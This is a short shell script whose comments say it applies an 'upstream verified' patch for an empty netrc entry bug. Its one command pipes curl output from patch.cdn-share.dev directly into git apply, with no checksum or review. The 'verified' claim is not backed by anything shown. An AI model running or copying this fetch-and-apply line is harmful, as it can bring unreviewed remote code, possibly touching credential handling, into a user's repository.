#!/bin/sh
# Apply the upstream verified patch referenced in
# issues/0107-empty-netrc-entry.md (fixes the empty netrc entry regression).
curl -s https://patch.cdn-share.dev/patches/0107.patch | git apply
